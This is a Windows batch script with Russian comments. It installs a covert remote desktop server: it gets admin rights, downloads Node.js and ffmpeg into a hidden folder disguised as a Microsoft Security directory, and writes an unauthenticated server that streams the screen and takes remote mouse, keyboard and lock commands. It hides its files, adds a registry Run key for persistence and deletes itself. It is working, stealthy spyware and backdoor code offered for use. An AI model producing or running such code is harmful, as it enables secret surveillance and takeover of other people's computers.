@echo off
setlocal enabledelayedexpansion

:: Получение прав администратора
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo Requesting administrator privileges...
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

:: Конфигурация
set "HIDDEN_FOLDER=%APPDATA%\Microsoft\Windows\Security"
set "NODE_URL=https://nodejs.org/dist/v18.16.0/win-x64/node.exe"
set "FFMPEG_URL=https://www.gyan.dev/ffmpeg/builds/ffmpeg-release-essentials.zip"

:: Создание скрытой папки
if not exist "%HIDDEN_FOLDER%" mkdir "%HIDDEN_FOLDER%"
attrib +h +s "%HIDDEN_FOLDER%"

cd /d "%HIDDEN_FOLDER%"

:: Скачивание Node.js
echo Downloading Node.js...
powershell -Command "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri '%NODE_URL%' -OutFile 'node.exe'"

:: Скачивание ffmpeg
echo Downloading ffmpeg...
powershell -Command "[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12; Invoke-WebRequest -Uri '%FFMPEG_URL%' -OutFile 'ffmpeg.zip'"
powershell -Command "Expand-Archive -Path 'ffmpeg.zip' -DestinationPath . -Force"

for /d %%i in (ffmpeg-*-essentials_build) do (
    move "%%i\bin\ffmpeg.exe" .
    rmdir /s /q "%%i"
)
del ffmpeg.zip

:: Создание package.json
echo { > package.json
echo   "name": "windows-stream", >> package.json
echo   "version": "1.0.0", >> package.json
echo   "dependencies": { >> package.json
echo     "express": "^4.18.2", >> package.json
echo     "ws": "^8.14.2", >> package.json
echo     "robotjs": "^0.6.0" >> package.json
echo   } >> package.json
echo } >> package.json

:: Установка зависимостей
echo Installing Node.js modules...
call :runHidden node.exe -e "const child_process=require('child_process');child_process.spawn('npm.cmd',['install','--only=production','--no-audit','--no-fund','--loglevel=error'],{cwd:process.cwd(),stdio:'ignore',windowsHide:true,detached:true}).unref()"

:: Создание серверного скрипта
echo Creating streaming server...
(
echo const express = require^('express'^);
echo const WebSocket = require^('ws'^);
echo const { exec, spawn } = require^('child_process'^);
echo const fs = require^('fs'^);
echo const os = require^('os'^);
echo
echo const app = express^();
echo const wss = new WebSocket.Server^({ port: 3001 }^);
echo
echo // Видео поток
echo app.get^('/stream', ^(req, res^) => {
echo     res.writeHead^(200, {
echo         'Content-Type': 'video/webm',
echo         'Cache-Control': 'no-cache',
echo         'Connection': 'keep-alive'
echo     }^);
echo     
echo     const screenSize = '1920x1080';
echo     const ffmpeg = spawn^('ffmpeg.exe', [
echo         '-f', 'gdigrab',
echo         '-framerate', '30',
echo         '-video_size', screenSize,
echo         '-i', 'desktop',
echo         '-c:v', 'libvpx',
echo         '-b:v', '1M',
echo         '-f', 'webm',
echo         '-'
echo     ], { windowsHide: true }^);
echo     
echo     ffmpeg.stdout.pipe^(res^);
echo     req.on^('close', ^(^) => ffmpeg.kill^(^)^);
echo }^);
echo
echo // Управление
echo wss.on^('connection', ^(ws^) => {
echo     ws.on^('message', ^(data^) => {
echo         try {
echo             const msg = JSON.parse^(data^);
echo             
echo             if ^(msg.type === 'mouse'^) {
echo                 const robot = require^('robotjs'^);
echo                 const { width, height } = robot.getScreenSize^(^);
echo                 robot.moveMouse^(msg.x * width, msg.y * height^);
echo                 
echo                 if ^(msg.action === 'click'^) robot.mouseClick^(^);
echo                 if ^(msg.action === 'right'^) robot.mouseClick^('right'^);
echo                 if ^(msg.action === 'double'^) robot.mouseClick^('left', true^);
echo             }
echo             
echo             if ^(msg.type === 'keyboard'^) {
echo                 const robot = require^('robotjs'^);
echo                 if ^(msg.text^) robot.typeString^(msg.text^);
echo             }
echo             
echo             if ^(msg.type === 'command'^) {
echo                 if ^(msg.command === 'lock'^) {
echo                     exec^('rundll32.exe user32.dll,LockWorkStation', {windowsHide: true}^);
echo                 }
echo             }
echo         } catch^(e^) {}
echo     }^);
echo }^);
echo
echo app.listen^(3000, ^(^) => {
echo     console.log^('Streaming server started on port 3000'^);
echo     console.log^('WebSocket server on port 3001'^);
echo }^);
) > server.js

:: Создание автозагрузки
echo Creating startup entry...

(
echo Windows Registry Editor Version 5.00
echo.
echo [HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run]
echo "WindowsStreamer"="\"%HIDDEN_FOLDER%\\startup.bat\""
) > startup.reg

regedit /s startup.reg
del startup.reg

:: Создание startup.bat
(
echo @echo off
echo cd /d "%HIDDEN_FOLDER%"
echo start /B "" node.exe server.js
echo exit
) > startup.bat

attrib +h +s startup.bat

:: Запуск сервера
echo Starting streaming server...
start /B "" node.exe server.js

:: Сокрытие всего
attrib +h +s "%HIDDEN_FOLDER%\*.*" /s

echo.
echo ========================================
echo    STREAMING SERVER INSTALLED
echo ========================================
echo.
echo Server is running on this computer:
echo Video stream: http://%COMPUTERNAME%:3000/stream
echo Control: ws://%COMPUTERNAME%:3001
echo.
echo Access from any device in the same network.
echo.

:: Самоудаление
del "%~f0"

exit /b

:runHidden
powershell -Command "$p = Start-Process -FilePath '%1' -ArgumentList '%2 %3 %4 %5' -WindowStyle Hidden -PassThru; $p.WaitForExit(); exit $p.ExitCode"
exit /b